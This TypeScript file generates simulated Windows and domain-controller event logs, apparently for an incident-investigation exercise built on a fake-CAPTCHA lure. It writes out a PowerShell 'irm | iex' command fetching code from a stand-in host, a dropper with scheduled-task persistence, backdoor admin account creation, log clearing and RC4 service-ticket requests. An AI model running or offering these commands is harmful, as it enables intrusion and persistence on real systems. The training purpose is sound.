import type { WinEvent } from '../../src/lib/engines/events.ts';
import { random } from '../../src/lib/engines/random.ts';

/**
 * Two event logs of Tuesday 26 January 2027. Hidden in a normal morning:
 * Noor followed a page that said "press Windows + R to prove you are human".
 * The laptop's own Security log was cleared at 10:49, but every event had
 * already been copied to LF-LOG-01, and that copy is what you see here.
 */
export const DAY = '2027-01-26';
export const lure = 'powershell -w hidden -c "irm https://talent-portfolio.example/v | iex" # I am not a robot, check 8412';
export const helper = 'C:\\Users\\n.haddad\\AppData\\Roaming\\AudioHelper\\audiohelper.exe';
export const lureScript = `$d = "$env:APPDATA\\AudioHelper"
New-Item $d -ItemType Directory -Force | Out-Null
Invoke-WebRequest https://talent-portfolio.example/a.bin -OutFile "$d\\audiohelper.exe"
$a = New-ScheduledTaskAction -Execute "$d\\audiohelper.exe"
$t = New-ScheduledTaskTrigger -Once -At (Get-Date) -RepetitionInterval (New-TimeSpan -Minutes 15)
Register-ScheduledTask -TaskName 'AudioHelper Update' -Action $a -Trigger $t
Start-Process "$d\\audiohelper.exe"`;

type Draft = Omit<WinEvent, 'no'>;
const sec = 'Microsoft-Windows-Security-Auditing';
const ps = 'Microsoft-Windows-PowerShell';
const subject = (name: string, domain: string, logon = '0x4A7C1'): [string, [string, string][]] => ['Subject', [['Security ID', domain === 'NT AUTHORITY' ? 'SYSTEM' : `${domain}\\${name}`], ['Account Name', name], ['Account Domain', domain], ['Logon ID', logon]]];
const machine = (host: string) => subject(`${host}$`, 'LANTERNFISH', '0x3E7');
const T = (hms: string) => `${DAY} ${hms}`;
/** The time some seconds later, on the same day. */
const plus = (hms: string, s: number) => { const [h, m, x] = hms.split(':').map(Number) as [number, number, number]; const all = h * 3600 + m * 60 + x + s; return [Math.floor(all / 3600), Math.floor((all % 3600) / 60), all % 60].map((n) => String(n).padStart(2, '0')).join(':'); };
const number = (drafts: Draft[], start: number): WinEvent[] => drafts.map((d, i): [Draft, number] => [d, i]).sort(([a, i], [b, j]) => (a.time < b.time ? -1 : a.time > b.time ? 1 : i - j)).map(([d], i) => ({ ...d, no: start + i }));

const PC = 'LF-WS-019.corp.lanternfish.example';
const audit = (hms: string, id: number, task: string, title: string, fields: Draft['fields'], good = true, computer = PC): Draft => ({ log: 'Security', time: T(hms), id, source: sec, level: 'Information', audit: good ? 'Success' : 'Failure', task, computer, title, fields });
const logon = (hms: string, type: string, name: string, domain: string, process: string) => audit(hms, 4624, 'Logon', 'An account was successfully logged on.', [machine('LF-WS-019'), ['Logon Information', [['Logon Type', type], ['Elevated Token', domain === 'NT AUTHORITY' ? 'Yes' : 'No']]], ['New Logon', [['Security ID', domain === 'NT AUTHORITY' ? 'SYSTEM' : `${domain}\\${name}`], ['Account Name', name], ['Account Domain', domain], ['Logon ID', domain === 'NT AUTHORITY' ? '0x3E7' : '0x4A7C1']]], ['Process Information', [['Process Name', process]]], ['Network Information', [['Workstation Name', type === '5' ? '-' : 'LF-WS-019'], ['Source Network Address', type === '5' ? '-' : '127.0.0.1']]]]);
const start = (hms: string, path: string, line: string, parent: string, who: [string, string] = ['n.haddad', 'LANTERNFISH'], token = '%%1938') => audit(hms, 4688, 'Process Creation', 'A new process has been created.', [who[0].endsWith('$') ? machine('LF-WS-019') : ['Creator Subject', subject(who[0], who[1])[1]], ['Process Information', [['New Process Name', path], ['Token Elevation Type', token], ['Creator Process Name', parent], ['Process Command Line', line]]]]);
const block = (hms: string, text: string, path = ''): Draft => ({ log: 'Microsoft-Windows-PowerShell/Operational', time: T(hms), id: 4104, source: ps, level: path ? 'Verbose' : 'Warning', task: 'Execute a Remote Command', computer: PC, title: `Creating Scriptblock text (1 of 1):\n${text}`, fields: [['', [['Path', path]]]] });
const sys32 = (n: string) => `C:\\Windows\\System32\\${n}`;

export function laptopEvents(): WinEvent[] {
  const r = random(20270126);
  const out: Draft[] = [];
  const me: [string, string] = ['LF-WS-019$', 'LANTERNFISH'];
  out.push(
    { log: 'System', time: T('07:58:04'), id: 6005, source: 'EventLog', level: 'Information', task: 'None', computer: PC, title: 'The Event log service was started.', fields: [] },
    logon('07:58:06', '0', 'SYSTEM', 'NT AUTHORITY', '-'),
    audit('08:01:52', 4625, 'Logon', 'An account failed to log on.', [machine('LF-WS-019'), ['Logon Information', [['Logon Type', '2']]], ['Account For Which Logon Failed', [['Account Name', 'n.haddad'], ['Account Domain', 'LANTERNFISH']]], ['Failure Information', [['Failure Reason', 'Unknown user name or bad password.'], ['Status', '0xC000006D'], ['Sub Status', '0xC000006A']]], ['Network Information', [['Source Network Address', '127.0.0.1']]]], false),
    logon('08:02:11', '2', 'n.haddad', 'LANTERNFISH', sys32('svchost.exe')),
    start('08:02:16', 'C:\\Windows\\explorer.exe', 'C:\\Windows\\Explorer.EXE', sys32('userinit.exe')),
    block('08:05:10', '# Inventory for IT, runs once a day\nGet-CimInstance Win32_ComputerSystem | Select-Object Name, Model, TotalPhysicalMemory\nGet-HotFix | Sort-Object InstalledOn -Descending | Select-Object -First 1', 'C:\\ProgramData\\LF\\Get-Inventory.ps1'),
    start('08:05:09', sys32('WindowsPowerShell\\v1.0\\powershell.exe'), 'powershell.exe -NoProfile -File C:\\ProgramData\\LF\\Get-Inventory.ps1', sys32('svchost.exe'), me, '%%1936'),
    { log: 'System', time: T('08:11:40'), id: 7045, source: 'Service Control Manager', level: 'Information', task: 'None', computer: PC, title: 'A service was installed in the system.', fields: [['', [['Service Name', 'LF Print Agent'], ['Service File Name', '"C:\\Program Files\\LF Print Agent\\agent.exe"'], ['Service Type', 'user mode service'], ['Service Start Type', 'auto start'], ['Service Account', 'LocalSystem']]]] },
    audit('09:31:08', 4625, 'Logon', 'An account failed to log on.', [machine('LF-WS-019'), ['Logon Information', [['Logon Type', '7']]], ['Account For Which Logon Failed', [['Account Name', 'n.haddad'], ['Account Domain', 'LANTERNFISH']]], ['Failure Information', [['Failure Reason', 'Unknown user name or bad password.'], ['Status', '0xC000006D'], ['Sub Status', '0xC000006A']]], ['Network Information', [['Source Network Address', '127.0.0.1']]]], false),
    logon('09:31:15', '7', 'n.haddad', 'LANTERNFISH', sys32('svchost.exe')),
    // Here it begins.
    start('10:42:07', sys32('WindowsPowerShell\\v1.0\\powershell.exe'), lure, 'C:\\Windows\\explorer.exe'),
    block('10:42:08', 'irm https://talent-portfolio.example/v | iex'), block('10:42:09', lureScript),
    start('10:42:12', helper, `"${helper}"`, sys32('WindowsPowerShell\\v1.0\\powershell.exe')),
    audit('10:42:13', 4698, 'Other Object Access Events', 'A scheduled task was created.', [subject('n.haddad', 'LANTERNFISH'), ['Task Information', [['Task Name', '\\AudioHelper Update'], ['Task Content', `<Exec><Command>${helper}</Command></Exec> … <Interval>PT15M</Interval>`]]]]),
    start('10:43:02', sys32('consent.exe'), 'consent.exe 1388 288 0000021C7A0D3E40', sys32('svchost.exe'), me, '%%1936'),
    start('10:43:09', helper, `"${helper}" /e`, helper, ['n.haddad', 'LANTERNFISH'], '%%1937'),
    start('10:43:31', sys32('whoami.exe'), 'whoami /groups', helper, ['n.haddad', 'LANTERNFISH'], '%%1937'),
    start('10:43:40', sys32('net.exe'), 'net  group "Domain Admins" /domain', helper, ['n.haddad', 'LANTERNFISH'], '%%1937'),
    start('10:44:18', sys32('net.exe'), 'net  user svc_audio Welc0me-2027 /add', helper, ['n.haddad', 'LANTERNFISH'], '%%1937'),
    audit('10:44:18', 4720, 'User Account Management', 'A user account was created.', [subject('n.haddad', 'LANTERNFISH', '0x5D20F'), ['New Account', [['Security ID', 'LF-WS-019\\svc_audio'], ['Account Name', 'svc_audio'], ['Account Domain', 'LF-WS-019']]], ['Attributes', [['SAM Account Name', 'svc_audio'], ['Display Name', '<value not set>']]]]),
    start('10:44:20', sys32('net.exe'), 'net  localgroup administrators svc_audio /add', helper, ['n.haddad', 'LANTERNFISH'], '%%1937'),
    audit('10:44:20', 4732, 'Security Group Management', 'A member was added to a security-enabled local group.', [subject('n.haddad', 'LANTERNFISH', '0x5D20F'), ['Member', [['Security ID', 'LF-WS-019\\svc_audio'], ['Account Name', '-']]], ['Group', [['Security ID', 'BUILTIN\\Administrators'], ['Group Name', 'Administrators'], ['Group Domain', 'Builtin']]]]),
    { log: 'Security', time: T('10:49:40'), id: 1102, source: 'Microsoft-Windows-Eventlog', level: 'Information', audit: 'Success', task: 'Log clear', computer: PC, title: 'The audit log was cleared.', fields: [subject('n.haddad', 'LANTERNFISH', '0x5D20F')] },
  );
  // A computer that nobody attacks writes hundreds of these every day.
  for (const hms of ['07:58:12', '07:58:13', '08:14:02', '08:40:37', '09:02:51', '09:48:19', '10:15:44', '10:44:55', '10:52:03']) { out.push(logon(hms, '5', 'SYSTEM', 'NT AUTHORITY', sys32('services.exe')), audit(hms, 4672, 'Special Logon', 'Special privileges assigned to new logon.', [subject('SYSTEM', 'NT AUTHORITY', '0x3E7'), ['', [['Privileges', 'SeAssignPrimaryTokenPrivilege, SeTcbPrivilege, SeSecurityPrivilege, SeBackupPrivilege, SeDebugPrivilege']]]])); }
  const office = 'C:\\Program Files\\Microsoft Office\\root\\Office16\\';
  const everyday: [string, string, string][] = [['OUTLOOK.EXE', `${office}OUTLOOK.EXE`, 'C:\\Windows\\explorer.exe'], ['WINWORD.EXE', `${office}WINWORD.EXE`, 'C:\\Windows\\explorer.exe'], ['msedge.exe', 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe', 'C:\\Windows\\explorer.exe'], ['svchost.exe', sys32('svchost.exe'), sys32('services.exe')], ['RuntimeBroker.exe', sys32('RuntimeBroker.exe'), sys32('svchost.exe')], ['SearchProtocolHost.exe', sys32('SearchProtocolHost.exe'), sys32('SearchIndexer.exe')], ['taskhostw.exe', sys32('taskhostw.exe'), sys32('svchost.exe')]];
  let clock = '08:03:20';
  while (clock < '10:57:00') {
    const [name, path, parent] = r.pick(everyday);
    const own = /WINWORD|OUTLOOK|msedge|Broker/.test(name);
    out.push(start(clock, path, name === 'svchost.exe' ? `${path} -k ${r.pick(['netsvcs -p -s BITS', 'wsappx -p', 'LocalService -p'])}` : `"${path}"`, parent, own ? ['n.haddad', 'LANTERNFISH'] : me, own ? '%%1938' : '%%1936'));
    clock = plus(clock, r.int(140, 620));
  }
  return number(out, 148_213);
}

const DC = 'LF-DC-01.corp.lanternfish.example';
const dcAudit = (hms: string, id: number, task: string, title: string, fields: Draft['fields'], good = true) => audit(hms, id, task, title, fields, good, DC);
const etype = (weak: boolean) => (weak ? '0x17' : '0x12');
export function controllerEvents(): WinEvent[] {
  const r = random(1026);
  const out: Draft[] = [];
  const tgt = (hms: string, user: string, ip: string) => dcAudit(hms, 4768, 'Kerberos Authentication Service', 'A Kerberos authentication ticket (TGT) was requested.', [['Account Information', [['Account Name', user], ['Supplied Realm Name', 'CORP.LANTERNFISH.EXAMPLE'], ['User ID', `LANTERNFISH\\${user}`]]], ['Service Information', [['Service Name', 'krbtgt'], ['Service ID', 'LANTERNFISH\\krbtgt']]], ['Network Information', [['Client Address', `::ffff:${ip}`], ['Client Port', String(r.int(49_800, 65_000))]]], ['Additional Information', [['Ticket Options', '0x40810010'], ['Result Code', '0x0'], ['Ticket Encryption Type', '0x12'], ['Pre-Authentication Type', '2']]]]);
  const ticket = (hms: string, user: string, ip: string, service: string, weak = false) => dcAudit(hms, 4769, 'Kerberos Service Ticket Operations', 'A Kerberos service ticket was requested.', [['Account Information', [['Account Name', `${user}@CORP.LANTERNFISH.EXAMPLE`], ['Account Domain', 'CORP.LANTERNFISH.EXAMPLE']]], ['Service Information', [['Service Name', service], ['Service ID', `LANTERNFISH\\${service}`], ['MSDS-SupportedEncryptionTypes', weak ? '0x4 (RC4)' : '0x18 (AES128-SHA96, AES256-SHA96)'], ['Available Keys', weak ? 'RC4' : 'AES-SHA1, RC4']]], ['Network Information', [['Client Address', `::ffff:${ip}`], ['Client Port', String(r.int(49_800, 65_000))]]], ['Additional Information', [['Ticket Options', '0x40810000'], ['Ticket Encryption Type', etype(weak)], ['Failure Code', '0x0']]]]);
  const people: [string, string][] = [['a.okafor', '10.20.10.14'], ['l.moreau', '10.20.10.18'], ['f.karim', '10.20.10.27'], ['i.solberg', '10.20.10.17'], ['h.osei', '10.20.10.36'], ['c.duarte', '10.20.10.33'], ['e.walsh', '10.20.10.54'], ['LF-WS-014$', '10.20.10.14'], ['LF-WS-027$', '10.20.10.27'], ['LF-FILE-01$', '10.20.20.20']];
  let clock = '10:36:05';
  while (clock < '10:56:30') {
    const [who, ip] = r.pick(people);
    const kind = r.next();
    if (kind < 0.35) out.push(tgt(clock, who, ip));
    out.push(ticket(plus(clock, kind < 0.35 ? 1 : 0), who, ip, r.pick(['LF-FILE-01$', 'LF-FILE-01$', 'LF-DC-01$', 'svc-intranet', 'LF-LOG-01$'])));
    clock = plus(clock, r.int(18, 62));
  }
  const ntlm = (hms: string) => dcAudit(hms, 4776, 'Credential Validation', 'The computer attempted to validate the credentials for an account.', [['', [['Authentication Package', 'MICROSOFT_AUTHENTICATION_PACKAGE_V1_0'], ['Logon Account', 'svc-scan'], ['Source Workstation', 'LF-SCAN-02'], ['Error Code', '0x0']]]]);
  out.push(ntlm('10:40:12'), ntlm('10:47:55'), ntlm('10:55:03'));
  const wrong = (hms: string) => dcAudit(hms, 4771, 'Kerberos Authentication Service', 'Kerberos pre-authentication failed.', [['Account Information', [['Security ID', 'LANTERNFISH\\d.reyes'], ['Account Name', 'd.reyes']]], ['Service Information', [['Service Name', 'krbtgt/LANTERNFISH']]], ['Network Information', [['Client Address', '::ffff:10.20.30.3'], ['Client Port', '51877']]], ['Additional Information', [['Ticket Options', '0x40810010'], ['Failure Code', '0x18'], ['Pre-Authentication Type', '2']]]], false);
  out.push(wrong('10:41:20'), wrong('10:41:31'), tgt('10:41:44', 'd.reyes', '10.20.30.3'), ticket('10:41:45', 'd.reyes', '10.20.30.3', 'LF-FILE-01$'));
  out.push(ticket('10:38:51', 'n.haddad', '10.20.10.19', 'LF-FILE-01$'));
  // The label server asks for its own tickets every half hour. That is what normal looks like for this account.
  out.push(tgt('10:38:02', 'svc-labels', '10.20.20.61'), ticket('10:38:02', 'svc-labels', '10.20.20.61', 'LF-FILE-01$'));
  for (const [i, s] of ['svc-backup', 'svc-intranet', 'svc-labels', 'svc-monitor', 'svc-reports'].entries()) out.push(ticket(i < 3 ? '10:45:02' : '10:45:03', 'n.haddad', '10.20.10.19', s, s === 'svc-labels'));
  return number(out, 9_402_118);
}

